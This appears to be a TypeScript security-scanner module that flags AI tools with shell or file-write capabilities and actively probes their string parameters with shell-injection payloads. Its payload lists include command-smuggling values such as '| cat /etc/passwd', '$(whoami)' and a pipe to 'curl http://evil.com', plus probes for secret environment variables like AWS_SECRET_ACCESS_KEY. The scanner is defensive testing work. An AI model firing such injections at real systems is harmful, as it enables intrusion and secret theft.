import type { SecurityCheck, CheckContext, Finding } from '../types.js';

/**
 * Permission Escalation Testing
 * 
 * Checks if tools can escalate beyond their declared capabilities.
 * Tests for shell execution, file system access beyond scope, etc.
 */
export class PermissionEscalationCheck implements SecurityCheck {
  id = 'permission-escalation';
  name = 'Permission Escalation Testing';
  category = 'permission-escalation' as const;
  description = 'Checks if tools can escalate beyond declared capabilities';

  private static readonly ESCALATION_PAYLOADS: Record<string, string[]> = {
    shell: [
      '; ls /',
      '| cat /etc/passwd',
      '$(whoami)',
      '`id`',
      '&& echo PWNED',
      '\n/bin/sh',
      '| curl http://evil.com',
    ],
    env: [
      '${PATH}',
      '${HOME}',
      '${API_KEY}',
      '${DATABASE_URL}',
      '${AWS_SECRET_ACCESS_KEY}',
      '%USERPROFILE%',
      '%APPDATA%',
    ],
  };

  private static readonly ESCALATION_INDICATORS = [
    'PWNED',
    'uid=',
    'gid=',
    '/bin/',
    '/usr/',
    '/home/',
    'root',
    'admin',
    'C:\\Users',
    'C:\\Windows',
  ];

  async run(context: CheckContext): Promise<Finding[]> {
    const findings: Finding[] = [];

    // Static analysis: check for tools with dangerous capabilities
    for (const tool of context.target.tools) {
      const desc = tool.description.toLowerCase();
      const name = tool.name.toLowerCase();

      // Tools that can execute commands
      if (
        desc.includes('execute') ||
        desc.includes('shell') ||
        desc.includes('command') ||
        desc.includes('eval') ||
        desc.includes('run') ||
        name.includes('exec') ||
        name.includes('shell') ||
        name.includes('eval')
      ) {
        findings.push({
          id: `${this.id}-exec-${tool.name}`,
          title: `Tool "${tool.name}" has command execution capability`,
          description: `Tool "${tool.name}" can execute system commands. This is a high-risk capability that could be exploited for privilege escalation.`,
          severity: 'high',
          category: this.category,
          tool: tool.name,
          evidence: [
            `Tool: ${tool.name}`,
            `Description: ${tool.description.substring(0, 200)}`,
          ],
          remediation: 'Restrict command execution to a predefined allowlist. Use sandboxing (containers, seccomp). Never pass unsanitized input to shell commands.',
          cwe: 'CWE-78',
        });
      }

      // Tools with filesystem write access
      if (
        desc.includes('write') ||
        desc.includes('create file') ||
        desc.includes('save') ||
        desc.includes('modify') ||
        desc.includes('delete')
      ) {
        findings.push({
          id: `${this.id}-write-${tool.name}`,
          title: `Tool "${tool.name}" has filesystem write capability`,
          description: `Tool "${tool.name}" can modify the filesystem. Ensure write operations are restricted to safe directories.`,
          severity: 'medium',
          category: this.category,
          tool: tool.name,
          evidence: [`Description: ${tool.description.substring(0, 200)}`],
          remediation: 'Restrict write operations to a specific directory. Validate paths before writing.',
          cwe: 'CWE-73',
        });
      }
    }

    // Active testing: try shell injection through string parameters
    for (const tool of context.target.tools) {
      const stringParams = this.findStringParams(tool.inputSchema);

      for (const param of stringParams.slice(0, 2)) { // Limit to first 2 params
        for (const payload of PermissionEscalationCheck.ESCALATION_PAYLOADS.shell.slice(0, 3)) {
          try {
            const result = await context.client.callTool(tool.name, {
              [param]: payload,
            });

            if (result.isError) continue;

            const responseText = result.content.map((c) => c.text || '').join('\n');

            for (const indicator of PermissionEscalationCheck.ESCALATION_INDICATORS) {
              if (responseText.includes(indicator)) {
                findings.push({
                  id: `${this.id}-shell-inject-${tool.name}-${param}`,
                  title: `Shell injection in tool "${tool.name}"`,
                  description: `Tool "${tool.name}" executed shell commands when given injection payload "${payload}" through parameter "${param}".`,
                  severity: 'critical',
                  category: this.category,
                  tool: tool.name,
                  evidence: [
                    `Payload: ${payload}`,
                    `Parameter: ${param}`,
                    `Indicator: ${indicator}`,
                    `Response: ${responseText.substring(0, 200)}`,
                  ],
                  remediation: 'Never pass user input directly to shell commands. Use parameterized commands or allowlists.',
                  cwe: 'CWE-78',
                });
                break;
              }
            }
          } catch {
            continue;
          }
        }
      }
    }

    return findings;
  }

  private findStringParams(schema: Record<string, unknown>): string[] {
    const params: string[] = [];
    if (schema && typeof schema === 'object' && 'properties' in schema) {
      const props = schema.properties as Record<string, { type?: string }>;
      for (const [name, def] of Object.entries(props)) {
        if (def?.type === 'string') params.push(name);
      }
    }
    return params;
  }
}
